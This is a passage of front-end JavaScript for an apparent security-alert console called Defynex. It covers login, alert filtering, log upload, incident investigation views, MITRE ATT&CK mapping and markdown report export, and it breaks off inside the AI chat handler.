/* Defynex console — vanilla JS, no build step, no third-party scripts.
 *
 * Security rules this file follows:
 *  - All server / log / AI text is inserted with textContent (never innerHTML),
 *    so a malicious log line or model reply cannot inject markup or script.
 *  - Requests use the HttpOnly session cookie (credentials: "include") and send
 *    the per-session CSRF token on every state-changing call.
 *  - No secrets in the browser. The API base comes from a <meta> tag.
 */
(() => {
  "use strict";

  // ---------------------------------------------------------------- utils
  const $ = (sel, root = document) => root.querySelector(sel);
  const $$ = (sel, root = document) => Array.from(root.querySelectorAll(sel));
  const reduceMotion = window.matchMedia("(prefers-reduced-motion: reduce)").matches;
  const SVGNS = "http://www.w3.org/2000/svg";

  /** h("div", {class: "x", onclick: fn, attrs: {...}}, child, "text") */
  function h(tag, props, ...kids) {
    const el = document.createElement(tag);
    if (props) {
      for (const [k, v] of Object.entries(props)) {
        if (v == null || v === false) continue;
        if (k === "class") el.className = v;
        else if (k === "text") el.textContent = v;
        else if (k === "attrs") for (const [a, av] of Object.entries(v)) { if (av != null && av !== false) el.setAttribute(a, av === true ? "" : String(av)); }
        else if (k === "dataset") Object.assign(el.dataset, v);
        else if (k.startsWith("on") && typeof v === "function") el.addEventListener(k.slice(2), v);
        else el[k] = v;
      }
    }
    append(el, kids);
    return el;
  }
  function append(el, kids) {
    for (const k of kids.flat(Infinity)) {
      if (k == null || k === false) continue;
      el.append(k instanceof Node ? k : document.createTextNode(String(k)));
    }
    return el;
  }
  function svg(tag, attrs = {}, ...kids) {
    const el = document.createElementNS(SVGNS, tag);
    for (const [k, v] of Object.entries(attrs)) el.setAttribute(k, String(v));
    kids.flat().forEach(k => k != null && el.append(k instanceof Node ? k : document.createTextNode(String(k))));
    return el;
  }
  const icon = (name, cls) => { const s = svg("svg", { "aria-hidden": "true", ...(cls ? { class: cls } : {}) }); s.append(svg("use", { href: "#i-" + name })); return s; };
  const fmtDate = d => new Date(d).toLocaleString(undefined, { month: "short", day: "numeric", hour: "2-digit", minute: "2-digit" });
  const fmtTime = d => new Date(d).toLocaleTimeString(undefined, { hour: "2-digit", minute: "2-digit", second: "2-digit" });
  const humanize = s => String(s || "").replace(/_/g, " ").replace(/^\w/, c => c.toUpperCase());
  const ago = d => {
    const s = (Date.now() - new Date(d).getTime()) / 1000;
    if (s < 60) return "just now";
    if (s < 3600) return Math.floor(s / 60) + " min ago";
    if (s < 86400) return Math.floor(s / 3600) + " h ago";
    return fmtDate(d);
  };

  function countUp(el, to, ms = 900) {
    to = Number(to) || 0;
    if (reduceMotion || to === 0) { el.textContent = String(to); return; }
    const start = performance.now();
    const step = now => {
      const t = Math.min(1, (now - start) / ms);
      el.textContent = String(Math.round(to * (1 - Math.pow(1 - t, 3))));
      if (t < 1) requestAnimationFrame(step);
    };
    requestAnimationFrame(step);
  }

  /** Types text into an element; resolves when done. Uses textContent only. */
  function typeText(el, text, cps = 220) {
    return new Promise(resolve => {
      if (reduceMotion || !text) { el.textContent = text || ""; resolve(); return; }
      el.classList.add("caret");
      const total = text.length, dur = Math.min(2600, (total / cps) * 1000), start = performance.now();
      const step = now => {
        const n = Math.ceil(total * Math.min(1, (now - start) / dur));
        el.textContent = text.slice(0, n);
        if (n < total && el.isConnected) requestAnimationFrame(step);
        else { el.textContent = text; el.classList.remove("caret"); resolve(); }
      };
      requestAnimationFrame(step);
    });
  }

  function toast(text, kind = "ok") {
    const t = h("div", { class: "toast" + (kind === "err" ? " err" : ""), attrs: { role: kind === "err" ? "alert" : "status" } }, h("i"), h("span", { text }));
    $("#toasts").append(t);
    setTimeout(() => { t.classList.add("out"); setTimeout(() => t.remove(), 320); }, kind === "err" ? 6000 : 3800);
  }

  // ------------------------------------------------------------------ API
  function apiBase() {
    const meta = ($('meta[name="defynex-api"]')?.content || "").trim();
    if (meta) return meta.replace(/\/+$/, "");
    const host = location.hostname;
    if (host === "localhost" || host === "127.0.0.1") return "http://localhost:8000";
    return "https://api." + host.replace(/^www\./, "");
  }
  const API = apiBase();

  class ApiError extends Error { constructor(status, msg) { super(msg); this.status = status; } }

  async function api(path, { method = "GET", json, form, signal } = {}) {
    const headers = {};
    let body;
    if (json !== undefined) { headers["Content-Type"] = "application/json"; body = JSON.stringify(json); }
    if (form) body = form;
    headers["X-Defynex"] = "1";
    if (method !== "GET" && state.session.csrf_token) headers["X-CSRF-Token"] = state.session.csrf_token;
    let res;
    try {
      res = await fetch(API + path, { method, headers, body, signal, credentials: "include", cache: "no-store", redirect: "error" });
    } catch (e) {
      if (e.name === "AbortError") throw e;
      setHealth(false);
      throw new ApiError(0, "Can't reach the Defynex API. Check your connection and try again.");
    }
    setHealth(true);
    let data = null;
    if (res.status !== 204) { try { data = await res.json(); } catch { data = null; } }
    if (!res.ok) {
      if (res.status === 401 && state.session.authenticated) { setSession({ authenticated: false, public_read: state.session.public_read }); }
      let msg = (data && typeof data.detail === "string") ? data.detail : `Request failed (${res.status}).`;
      if (res.status === 429 && !/^Daily/.test(msg)) msg = "Rate limit reached. Wait a few minutes and try again.";
      throw new ApiError(res.status, msg);
    }
    return data;
  }

  // ---------------------------------------------------------------- state
  const state = {
    session: { authenticated: false, public_read: false, allow_register: false, google_enabled: false, is_admin: false, csrf_token: null, username: null },
    view: "overview",
    alertId: null,
    alerts: [],
    summary: null,
    filters: { severity: null, status: null, q: "" },
    chats: new Map(), // alertId|"global" -> [{role, content}]
    healthy: null,
    ready: false,
  };
  // Everything except the AI features works without signing in.
  const canRead = () => true;
  const canWrite = () => true;
  const canAI = () => state.session.authenticated;

  function setHealth(on) {
    // API status is intentionally not shown on the site (it looked like a demo).
    // Health is still tracked internally; nothing is displayed.
    if (state.healthy === on) return;
    state.healthy = on;
    const el = $("#api-state");
    if (!el) return;
    el.dataset.on = on ? "1" : "0";
  }

  function setSession(s) {
    const was = state.session.authenticated;
    state.session = {
      authenticated: !!s.authenticated, public_read: !!s.public_read, allow_register: !!s.allow_register, google_enabled: !!s.google_enabled, is_admin: !!s.is_admin,
      csrf_token: s.csrf_token || null, username: s.username || null,
    };
    const mb = $("#members-btn"); if (mb) mb.hidden = !state.session.is_admin;
    if (!state.session.is_admin && state.view === "members") state.view = "overview";
    const btn = $("#auth-btn");
    btn.textContent = state.session.authenticated ? "Sign out" : "Sign in";
    const foot = $("#rail-foot");
    foot.replaceChildren(...(state.session.authenticated
      ? [h("strong", { text: state.session.username }), "Signed in"]
      : ["Not signed in"]));
    if (was !== state.session.authenticated) { state.alerts = []; state.summary = null; refreshData().then(render); }
  }

  async function refreshData() {
    if (!canRead()) { updateCounts(); return; }
    const p = new URLSearchParams();
    if (state.filters.severity) p.set("severity", state.filters.severity);
    if (state.filters.status) p.set("status", state.filters.status);
    if (state.filters.q) p.set("q", state.filters.q);
    try {
      const [alerts, summary] = await Promise.all([api("/api/alerts?" + p), api("/api/alerts/summary")]);
      state.alerts = Array.isArray(alerts) ? alerts : [];
      state.summary = summary;
    } catch (e) {
      if (e.status !== 401) toast(e.message, "err");
    }
    updateCounts();
  }
  function updateCounts() {
    const n = state.summary?.by_status?.Open || 0;
    const el = $("#open-count");
    el.hidden = !n || !canRead();
    el.textContent = String(n);
    el.setAttribute("aria-label", n + " open alerts");
  }

  // ----------------------------------------------------------------- auth UI
  const dlg = $("#login-dlg");
  let authMode = "login"; // "login" | "register" | "verify"
  let pendingEmail = "";
  function setAuthMode(mode) {
    authMode = mode;
    const reg = mode === "register", ver = mode === "verify";
    $("#login-title").textContent = ver ? "Check your email" : reg ? "Create an account" : "Sign in";
    $("#login-sub").textContent = ver
      ? "We sent a 6-digit code to " + pendingEmail + ". It expires in 10 minutes."
      : reg ? "Use a real email address (Gmail, Outlook, etc.). Temporary mail is not accepted. You'll get a verification code."
            : "Sign in to your Defynex account.";
    $("#login-user-label").textContent = reg ? "Email" : "Email or username";
    $("#login-user").type = reg ? "email" : "text";
    $("#login-user").parentElement.hidden = ver;
    $("#login-pass").parentElement.hidden = ver;
    $("#login-code-field").hidden = !ver;
    $("#login-pass2-field").hidden = !reg;
    $("#login-pass").autocomplete = reg ? "new-password" : "current-password";
    $("#login-submit").textContent = ver ? "Verify and sign in" : reg ? "Send code" : "Sign in";
    $("#login-switch").textContent = reg || ver ? "Back to sign in" : "Create an account";
    $("#login-switch").parentElement.hidden = !state.session.allow_register && mode === "login";
    $("#google-wrap").hidden = !(state.session.google_enabled && !ver);
    $("#login-err").textContent = "";
  }
  $("#login-switch").addEventListener("click", () => setAuthMode(authMode === "login" ? "register" : "login"));
  $("#google-btn").addEventListener("click", () => { window.location.href = API + "/api/auth/google/start"; });
  function openLogin() {
    setAuthMode("login");
    $("#login-form").reset();
    if (typeof dlg.showModal === "function") dlg.showModal(); else dlg.setAttribute("open", "");
    setTimeout(() => $("#login-user").focus(), 30);
  }
  $("#login-cancel").addEventListener("click", () => dlg.close());
  $("#login-form").addEventListener("submit", async ev => {
    ev.preventDefault();
    const u = $("#login-user").value.trim(), pw = $("#login-pass").value;
    const err = $("#login-err");
    let url, payload, busy;
    if (authMode === "verify") {
      const code = $("#login-code").value.trim();
      if (!/^[0-9]{6}$/.test(code)) { err.textContent = "Enter the 6-digit code."; return; }
      url = "/api/auth/register/verify"; payload = { email: pendingEmail, code };
      busy = "Verifying";
    } else if (authMode === "register") {
      if (!/^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(u)) { err.textContent = "Enter a valid email address."; return; }
      if (pw.length < 12) { err.textContent = "Password must be at least 12 characters."; return; }
      if (pw !== $("#login-pass2").value) { err.textContent = "Passwords do not match."; return; }
      url = "/api/auth/register/start"; payload = { email: u, password: pw };
      busy = "Sending code";
    } else {
      if (!u || !pw) { err.textContent = "Enter your email and password."; return; }
      url = "/api/auth/login"; payload = { username: u, password: pw };
      busy = "Signing in";
    }
    const btn = $("#login-submit");
    const wasMode = authMode;
    btn.disabled = true; btn.replaceChildren(h("span", { class: "spin" }), busy);
    try {
      const res = await api(url, { method: "POST", json: payload });
      if (wasMode === "register") {
        pendingEmail = u.toLowerCase();
        setAuthMode("verify");
        $("#login-code").value = "";
        $("#login-code").focus();
        return;
      }
      $("#login-pass").value = ""; $("#login-pass2").value = ""; $("#login-code").value = "";
      dlg.close();
      setSession(res);
      toast(wasMode === "verify" ? "Account created. Welcome to Defynex." : "Signed in as " + res.username + ".");
    } catch (e) {
      err.textContent = e.status === 401 ? "Incorrect email or password." : e.message;
    } finally {
      btn.disabled = false;
      btn.textContent = authMode === "verify" ? "Verify and sign in" : authMode === "register" ? "Send code" : "Sign in";
    }
  });
  $("#auth-btn").addEventListener("click", async () => {
    if (!state.session.authenticated) { openLogin(); return; }
    try { await api("/api/auth/logout", { method: "POST" }); } catch { /* session may already be gone */ }
    setSession({ authenticated: false, public_read: state.session.public_read });
    state.chats.clear();
    toast("Signed out.");
  });

  // ---------------------------------------------------------------- shell
  const stage = $("#stage");
  function go(view, alertId = null) {
    state.view = view; state.alertId = alertId;
    $$(".rail-btn").forEach(b => b.setAttribute("aria-current", (b.dataset.view === view || (view === "investigate" && b.dataset.view === "alerts")) ? "page" : "false"));
    render();
    stage.scrollTop = 0;
  }
  $$(".rail-btn").forEach(b => b.addEventListener("click", () => go(b.dataset.view)));

  function render() {
    const v = state.view;
    let node;
    if (!state.ready) node = h("div", { class: "view" }, h("div", { class: "sk" }));
    else if (v === "chat" && !canAI()) node = gateView(v);
    else if (v === "overview") node = overviewView();
    else if (v === "alerts") node = alertsView();
    else if (v === "investigate") node = investigateView(state.alertId);
    else if (v === "ioc") node = iocView();
    else if (v === "email") node = emailView();
    else if (v === "decode") node = decodeView();
    else if (v === "phish") node = phishView();
    else if (v === "members") node = membersView();
    else node = chatView();
    stage.replaceChildren(node);
  }


  function membersView() {
    const head = h("div", { class: "view-head" },
      h("div", null, h("h3", { text: "Members" }), h("p", { text: "Registered members. Admin only." })));
    const body = h("div", { class: "card" }, h("p", { text: "Loading members..." }));
    api("/api/admin/members").then(data => {
      if (!data.members.length) { body.replaceChildren(h("p", { text: "No registered members yet." })); return; }
      const rows = data.members.map(m => h("div", { class: "row-main" },
        h("div", { class: "row-title", text: m.username }),
        h("div", { class: "row-meta", text: "Registered " + (m.registered_at ? fmtDate(m.registered_at) : "-") +
          "  \u00b7  Last login " + (m.last_login_at ? fmtDate(m.last_login_at) : "never") +
          "  \u00b7  Active sessions " + m.active_sessions })));
      body.replaceChildren(h("p", { text: data.count + " registered member(s)" }), ...rows);
    }).catch(() => { body.replaceChildren(h("p", { text: "Could not load members. Admin sign-in required." })); });
    return h("div", { class: "view" }, head, body);
  }

  function gateView(v) {
    const what = "chat with the AI assistant";
    return h("div", { class: "gate view" }, h("div", { class: "gate-inner" },
      icon("lock", "lock"),
      h("h3", { text: "Sign in to " + what }),
      h("p", { text: "The AI assistant is free for everyone with an account. Alerts, log uploads and the IOC analyzer work without signing in." }),
      h("button", { class: "btn btn-signal", type: "button", text: "Sign in", onclick: openLogin }),
    ));
  }

  const sevBadge = s => h("span", { class: "sev sev-" + (["Critical", "Medium", "Low"].includes(s) ? s : "Low"), text: s });
  const SEV_COLOR = { Critical: "var(--crit)", Medium: "var(--med)", Low: "var(--low)" };

  function alertRow(a, i) {
    const rail = h("span", { class: "sev-rail" });
    rail.style.background = SEV_COLOR[a.severity] || "var(--low)";
    const btn = h("button", { class: "row enter", type: "button", onclick: () => go("investigate", a.id) },
      rail,
      h("span", { class: "row-main" },
        h("div", { class: "row-title", text: a.title }),
        h("div", { class: "row-meta", text: [a.host, a.user, a.source, ago(a.created_at)].filter(Boolean).join("  ·  ") })),
      h("span", { class: "row-end" }, h("span", { class: "status status-" + a.status, text: a.status }), sevBadge(a.severity)),
    );
    btn.style.animationDelay = Math.min(i, 12) * 35 + "ms";
    return h("li", null, btn);
  }

  // ------------------------------------------------------------- overview
  function overviewView() {
    const s = state.summary;
    const head = h("div", { class: "view-head" },
      h("div", null, h("h3", { text: "Overview" }), h("p", { text: "Correlated alerts across every log source you've uploaded." })),
      canWrite() ? h("button", { class: "btn btn-line btn-sm", type: "button", onclick: () => go("alerts") }, icon("upload"), "Upload logs") : null);
    if (!s) {
      refreshData().then(() => state.view === "overview" && state.summary && render());
      return h("div", { class: "view" }, head, h("div", { class: "ov-grid" },
        ...[7, 5, 7, 5].map(n => { const d = h("div", { class: "sk" }); d.style.gridColumn = "span " + n; d.style.height = "220px"; return d; })));
    }
    if (!s.total) {
      return h("div", { class: "view" }, head, h("div", { class: "card empty" },
        h("h5", { text: "No alerts yet" }),
        h("p", { text: canWrite() ? "Upload a Sysmon or Windows Event Log export to run detection. Alerts appear here as soon as the file is processed." : "Alerts appear here once an analyst uploads log data." }),
        canWrite() ? h("button", { class: "btn btn-signal", type: "button", onclick: () => go("alerts") }, icon("upload"), "Upload logs") : null));
    }

    // donut
    const C = 2 * Math.PI * 70, sev = s.by_severity, total = s.total || 1;
    const donut = svg("svg", { class: "donut", viewBox: "0 0 180 180", role: "img", "aria-label": `${s.total} alerts: ${sev.Critical} critical, ${sev.Medium} medium, ${sev.Low} low` });
    donut.append(svg("circle", { cx: 90, cy: 90, r: 70, stroke: "var(--harbor)" }));
    let offset = 0; const arcs = [];
    for (const k of ["Critical", "Medium", "Low"]) {
      const len = (sev[k] / total) * C;
      const arc = svg("circle", { class: "arc", cx: 90, cy: 90, r: 70, stroke: SEV_COLOR[k], "stroke-dasharray": `0 ${C}`, "stroke-dashoffset": -offset });
      arcs.push([arc, len]); donut.append(arc); offset += len;
    }
    const totalText = svg("text", { class: "donut-total", x: 90, y: 96 }, "0");
    donut.append(totalText, svg("text", { class: "donut-sub", x: 90, y: 118 }, "alerts"));
    requestAnimationFrame(() => requestAnimationFrame(() => arcs.forEach(([a, len]) => a.setAttribute("stroke-dasharray", `${Math.max(0, len - (len > 4 ? 3 : 0))} ${C}`))));
    countUp(totalText, s.total);

    const legend = h("div", { class: "legend" }, ...["Critical", "Medium", "Low"].map(k => {
      const sw = h("i"); sw.style.background = SEV_COLOR[k];
      const b = h("b", { text: "0" }); countUp(b, sev[k]);
      return h("div", { class: "legend-row" }, sw, h("span", { text: k }), b);
    }));

    const st = s.by_status;
    const bar = h("div", { class: "bar", attrs: { role: "img", "aria-label": `${st.Open} open, ${st.Investigating} investigating, ${st.Closed} closed` } });
    const segs = [["Open", "var(--ink)"], ["Investigating", "var(--med)"], ["Closed", "var(--dim)"]].map(([k, c]) => { const i = h("i"); i.style.background = c; bar.append(i); return [i, k]; });
    requestAnimationFrame(() => requestAnimationFrame(() => segs.forEach(([i, k]) => { i.style.width = ((st[k] / total) * 100) + "%"; })));
    const stat = (label, val) => { const b = h("b", { text: "0" }); countUp(b, val); return h("div", { class: "stat" }, h("span", { text: label }), b); };

    const latest = state.alerts.slice(0, 6);
    const techs = s.top_techniques || [];
    return h("div", { class: "view" }, head, h("div", { class: "ov-grid" },
      h("div", { class: "card ov-hero" }, donut, legend),
      h("div", { class: "card ov-side" },
        stat("Open", st.Open), stat("Investigating", st.Investigating), bar,
        stat("Hosts affected", s.hosts), stat("Events analysed", s.events)),
      h("div", { class: "card ov-latest" },
        h("div", { class: "card-h" }, h("h4", { text: "Latest incidents" }), h("button", { class: "btn btn-quiet btn-sm", type: "button", text: "All alerts", onclick: () => go("alerts") })),
        h("ul", { class: "rows" }, latest.map(alertRow))),
      h("div", { class: "card ov-mitre" },
        h("div", { class: "card-h" }, h("h4", { text: "Most seen ATT&CK techniques" })),
        techs.length ? h("div", null, techs.map(t => h("div", { class: "tech" }, h("code", { text: t.id }), h("span", { text: t.name }), h("small", { text: t.tactic }), h("span", { class: "n", text: String(t.count) }))))
          : h("p", { class: "empty", text: "No techniques mapped yet." })),
    ));
  }

  // --------------------------------------------------------------- alerts
  function alertsView() {
    const list = h("ul", { class: "rows" });
    const card = h("div", { class: "card" }, list);
    const fill = () => {
      if (!state.alerts.length) {
        const filtered = state.filters.severity || state.filters.status || state.filters.q;
        list.replaceChildren(h("li", { class: "empty" },
          h("h5", { text: filtered ? "No alerts match these filters" : "No alerts yet" }),
          h("p", { text: filtered ? "Clear a filter or try a different host name." : "Upload a log export above to run detection." })));
      } else list.replaceChildren(...state.alerts.map(alertRow));
    };
    fill();

    let searchTimer;
    const search = h("label", { class: "search" }, icon("search"), h("span", { class: "sr-only", text: "Search alerts" }),
      h("input", { type: "search", placeholder: "Search by title or host", value: state.filters.q, maxLength: 120,
        oninput: e => { clearTimeout(searchTimer); searchTimer = setTimeout(async () => { state.filters.q = e.target.value.trim(); await refreshData(); fill(); }, 250); } }));
    const chipGroup = (key, values) => h("div", { class: "chips", attrs: { role: "group", "aria-label": "Filter by " + key } },
      ...values.map(v => h("button", { class: "chip", type: "button", text: v, attrs: { "aria-pressed": String(state.filters[key] === v) },
        onclick: async e => {
          state.filters[key] = state.filters[key] === v ? null : v;
          $$("button", e.currentTarget.parentElement).forEach(b => b.setAttribute("aria-pressed", String(state.filters[key] === b.textContent)));
          await refreshData(); fill();
        } })));

    return h("div", { class: "view" },
      h("div", { class: "view-head" }, h("div", null, h("h3", { text: "Alerts" }), h("p", { text: "Every incident Defynex has correlated, newest first." }))),
      canWrite() ? dropZone(fill) : null,
      h("div", { class: "toolbar" }, search, chipGroup("severity", ["Critical", "Medium", "Low"]), chipGroup("status", ["Open", "Investigating", "Closed"])),
      card);
  }

  function dropZone(onDone) {
    const input = h("input", { type: "file", accept: ".jsonl,.ndjson,.json,.log,.txt", class: "sr-only", attrs: { tabindex: "-1" } });
    const status = h("span", { text: "JSON Lines from Sysmon, Windows Event Log, EDR or mail gateway. Up to 2 MB." });
    const btn = h("button", { class: "btn btn-signal btn-sm", type: "button", text: "Choose file", onclick: () => input.click() });
    const zone = h("div", { class: "drop" }, icon("upload"), h("div", null, h("strong", { text: "Drop a log file to run detection" }), status), btn, input);
    const upload = async file => {
      if (!file) return;
      if (file.size > 2 * 1024 * 1024) { toast("That file is over 2 MB. Split it and upload the parts.", "err"); return; }
      btn.disabled = true; btn.replaceChildren(h("span", { class: "spin" }), "Processing");
      status.textContent = "Processing " + file.name + "…";
      const bar = h("div", { class: "progress" }, h("i")); zone.children[1].append(bar);
      const fd = new FormData(); fd.append("file", file);
      try {
        const r = await api("/api/alerts/ingest-logs", { method: "POST", form: fd });
        toast(`Processed ${r.ingested_events} events — ${r.alerts_created} new alert${r.alerts_created === 1 ? "" : "s"}.`);
        status.textContent = `Last upload: ${file.name}, ${r.ingested_events} events, ${r.alerts_created} alert${r.alerts_created === 1 ? "" : "s"}` + (r.skipped_lines ? `, ${r.skipped_lines} lines skipped` : "") + ".";
        await refreshData(); onDone();
      } catch (e) { toast(e.message, "err"); status.textContent = e.message; }
      finally { bar.remove(); btn.disabled = false; btn.textContent = "Choose file"; input.value = ""; }
    };
    input.addEventListener("change", () => upload(input.files[0]));
    ["dragenter", "dragover"].forEach(t => zone.addEventListener(t, e => { e.preventDefault(); zone.classList.add("over"); }));
    ["dragleave", "drop"].forEach(t => zone.addEventListener(t, e => { e.preventDefault(); zone.classList.remove("over"); }));
    zone.addEventListener("drop", e => upload(e.dataTransfer.files[0]));
    return zone;
  }

  // ---------------------------------------------------------- investigate
  const HOT = new Set(["credential_dump", "ransomware_activity", "defender_disabled"]);
  const WARM = new Set(["powershell_encoded", "file_download", "successful_logon_after_failures", "outbound_connection", "autorun_created", "phishing_email"]);

  function investigateView(id) {
    const view = h("div", { class: "view" },
      h("button", { class: "btn btn-quiet btn-sm back", type: "button", onclick: () => go("alerts") }, icon("back"), "Alerts"),
      h("div", { class: "sk" }), h("div", { class: "sk" }));
    $$(".sk", view).forEach((s, i) => { s.style.height = i ? "320px" : "90px"; s.style.marginBottom = "16px"; });
    loadInvestigation(id, view);
    return view;
  }

  async function loadInvestigation(id, view) {
    let detail;
    try { detail = await api("/api/alerts/" + encodeURIComponent(id)); }
    catch (e) { view.replaceChildren(h("div", { class: "card empty" }, h("h5", { text: "Couldn't open this alert" }), h("p", { text: e.message }), h("button", { class: "btn btn-line", type: "button", text: "Back to alerts", onclick: () => go("alerts") }))); return; }
    if (state.alertId !== id) return;

    const statusSel = h("select", { class: "status-select", attrs: { "aria-label": "Alert status" }, disabled: !canWrite(),
      onchange: async e => {
        const val = e.target.value;
        try { await api(`/api/alerts/${id}/status`, { method: "PATCH", json: { status: val } }); toast("Status set to " + val + "."); refreshData(); }
        catch (err) { toast(err.message, "err"); e.target.value = detail.status; }
      } }, ...["Open", "Investigating", "Closed"].map(s => h("option", { value: s, text: s, selected: s === detail.status })));

    const summaryP = h("p", { text: "" });
    const summaryTag = h("span", { class: "tag", text: "Analysing" });
    const summaryCard = h("div", { class: "summary" }, h("h4", null, icon("spark"), "Investigation summary", summaryTag), summaryP);
    const refreshBtn = h("button", { class: "btn btn-quiet btn-sm", type: "button", text: "Re-run analysis", hidden: true });

    const timeline = h("ol", { class: "timeline" }, ...detail.events.map((e, i) => {
      const li = h("li", { class: HOT.has(e.event_type) ? "hot" : WARM.has(e.event_type) ? "warm" : "" },
        h("div", { class: "tl-top" }, h("span", { class: "tl-time", text: fmtTime(e.timestamp) }), h("span", { class: "tl-type", text: humanize(e.event_type) })),
        h("div", { class: "tl-detail", text: e.detail }));
      li.style.animationDelay = Math.min(i, 20) * 60 + "ms";
      return li;
    }));

    const mitreBox = h("div", { class: "mitre-grid" }, h("p", { class: "status", text: "Loading techniques…" }));
    const recs = h("ol", { class: "recs" });

    view.replaceChildren(
      h("button", { class: "btn btn-quiet btn-sm back", type: "button", onclick: () => go("alerts") }, icon("back"), "Alerts"),
      h("div", { class: "inv-head" },
        h("div", null, sevBadge(detail.severity), h("h3", { text: detail.title }),
          h("div", { class: "meta" }, ...[["Host", detail.host], ["User", detail.user || "unknown"], ["Source", detail.source], ["Raised", fmtDate(detail.created_at)]]
            .map(([k, v]) => h("span", null, k + ": ", h("b", { text: v || "—" }))))),
        h("div", { class: "inv-actions" }, statusSel)),
      h("div", { class: "inv-grid" },
        h("div", { class: "col" },
          summaryCard,
          h("div", { class: "card" }, h("div", { class: "card-h" }, h("h4", { text: `Timeline · ${detail.events.length} events` })), timeline),
          reportCard(id)),
        h("div", { class: "col" },
          h("div", { class: "card" }, h("div", { class: "card-h" }, h("h4", { text: "MITRE ATT&CK" })), mitreBox),
          h("div", { class: "card" }, h("div", { class: "card-h" }, h("h4", { text: "Next steps" })), recs),
          chatCard(id, "compact"))),
    );

    // Techniques from the alert itself (works without sign-in in public-read mode).
    const techIds = (detail.mitre_techniques || "").split(",").filter(Boolean);
    const runInvestigation = async (refresh = false) => {
      summaryTag.textContent = "Analysing"; summaryP.textContent = ""; summaryP.classList.add("caret");
      try {
        const inv = await api(`/api/alerts/${id}/investigate${refresh ? "?refresh=true" : ""}`, { method: "POST" });
        if (state.alertId !== id) return;
        summaryTag.textContent = inv.ai_generated ? "AI analysis" : "Rule-based analysis";
        await typeText(summaryP, inv.summary);
        mitreBox.replaceChildren(...(inv.mitre.length ? inv.mitre.map(t => h("div", { class: "mitre" }, h("code", { text: t.id }), h("span", { text: t.name }), h("small", { text: t.tactic }))) : [h("p", { class: "status", text: "No techniques mapped." })]));
        recs.replaceChildren(...inv.recommendations.map(r => h("li", { text: r })));
        if (detail.status === "Open") { statusSel.value = "Investigating"; refreshData(); }
        refreshBtn.hidden = false;
      } catch (e) {
        summaryP.classList.remove("caret");
        summaryTag.textContent = "Unavailable";
        summaryP.textContent = e.message;
        mitreBox.replaceChildren(...techIds.map(t => h("div", { class: "mitre" }, h("code", { text: t }), h("span", { text: "Technique" }))));
      }
    };
    refreshBtn.addEventListener("click", () => { refreshBtn.hidden = true; runInvestigation(true); });
    summaryCard.append(refreshBtn);
    runInvestigation();
  }

  function reportCard(id) {
    const body = h("div", { class: "card-b report-body" }, h("p", { class: "status", text: "Generate a structured report with executive summary, root cause, affected systems, indicators and recommendations." }));
    const dl = h("button", { class: "btn btn-line btn-sm", type: "button", text: "Download .md", hidden: true });
    const gen = h("button", { class: "btn btn-signal btn-sm", type: "button", text: canAI() ? "Generate report" : "Sign in for AI report" });
    let report = null;
    gen.addEventListener("click", async () => {
      if (!canAI()) { openLogin(); return; }
      gen.disabled = true; gen.replaceChildren(h("span", { class: "spin" }), "Writing report");
      try {
        report = await api(`/api/alerts/${id}/report`, { method: "POST" });
        const sec = (title, content) => h("div", null, h("h5", { text: title }), content);
        const list = (arr, cls) => (arr && arr.length) ? h("ul", null, arr.map(x => h("li", { class: cls, text: String(x) }))) : h("p", { text: "—" });
        body.replaceChildren(
          sec("Executive summary", h("p", { text: report.executive_summary })),
          sec("Root cause", h("p", { text: report.root_cause })),
          sec("Affected systems", list(report.affected_systems)),
          sec("Indicators of compromise", list(report.indicators_of_compromise, "ioc")),
          sec("Recommendations", list(report.recommendations)));
        body.style.animation = "viewIn .5s var(--ease)";
        dl.hidden = false; gen.textContent = "Regenerate";
        toast("Report generated.");
      } catch (e) { toast(e.message, "err"); gen.textContent = "Generate report"; }
      finally { gen.disabled = false; if (gen.querySelector(".spin")) gen.textContent = "Generate report"; }
    });
    dl.addEventListener("click", () => {
      if (!report) return;
      const md = toMarkdown(report);
      const url = URL.createObjectURL(new Blob([md], { type: "text/markdown;charset=utf-8" }));
      const a = h("a", { href: url, download: `defynex-incident-${report.alert_id || id}.md` });
      document.body.append(a); a.click(); a.remove();
      setTimeout(() => URL.revokeObjectURL(url), 1000);
    });
    return h("div", { class: "card" }, h("div", { class: "card-h" }, h("h4", { text: "Incident report" }), h("div", { class: "inv-actions" }, dl, gen)), body);
  }

  function toMarkdown(r) {
    const li = a => (a || []).map(x => `- ${String(x).replace(/\r?\n/g, " ")}`).join("\n") || "- —";
    return [
      `# Incident report: ${r.alert_title}`, "",
      `| Field | Value |`, `| --- | --- |`,
      `| Severity | ${r.severity} |`, `| Status | ${r.status || ""} |`, `| Host | ${r.host || ""} |`, `| User | ${r.user || ""} |`,
      `| Generated | ${new Date().toISOString()} |`, "",
      `## Executive summary`, r.executive_summary, "",
      `## Root cause`, r.root_cause, "",
      `## Affected systems`, li(r.affected_systems), "",
      `## Indicators of compromise`, li(r.indicators_of_compromise), "",
      `## MITRE ATT&CK`, li((r.mitre_techniques || []).map(t => `${t.id} ${t.name} (${t.tactic})`)), "",
      `## Recommendations`, li(r.recommendations), "",
      `## Timeline`, li((r.timeline || []).map(e => `${e.timestamp} [${e.event_type}] ${e.detail}`)), "",
    ].join("\n");
  }

  // ----------------------------------------------------------------- chat
  function chatCard(alertId, mode) {
    const key = alertId ?? "global";
    if (!state.chats.has(key)) state.chats.set(key, []);
    const history = state.chats.get(key);
    const log = h("div", { class: "chat-log", attrs: { "aria-live": "polite" } });
    const draw = m => h("div", { class: "msg " + (m.role === "user" ? "me" : "ai"), text: m.content });
    history.forEach(m => log.append(draw(m)));

    const ta = h("textarea", { rows: 1, maxLength: 2000, placeholder: alertId ? "Ask about this incident" : "Ask a security question", attrs: { "aria-label": "Message" }, disabled: !canAI() });
    const send = h("button", { class: "btn btn-signal", type: "button", attrs: { "aria-label": "Send" }, disabled: !canAI() }, icon("send"));
    const suggestions = alertId
      ? ["Why is this rated critical?", "What should I contain first?", "Which accounts are at risk?"]
      : ["What is MITRE T1003?", "How do I triage a brute-force alert?", "How do attackers abuse certutil?"];
    const sug = h("div", { class: "suggest" }, ...suggestions.map(s => h("button", { class: "chip", type: "button", text: s, disabled: !canAI(), onclick: () => { ta.value = s; submit(); } })));
    if (history.length) sug.hidden = true;

    let busy = false;
    async function submit() {
      const text = ta.value.trim();
      if (!text || busy) return;
      busy = true; send.disabled = true; sug.hidden = true;
      history.push({ role: "user", content: text });
      log.append(draw({ role: "user", content: text }));
      ta.value = ""; ta.style.height = "";
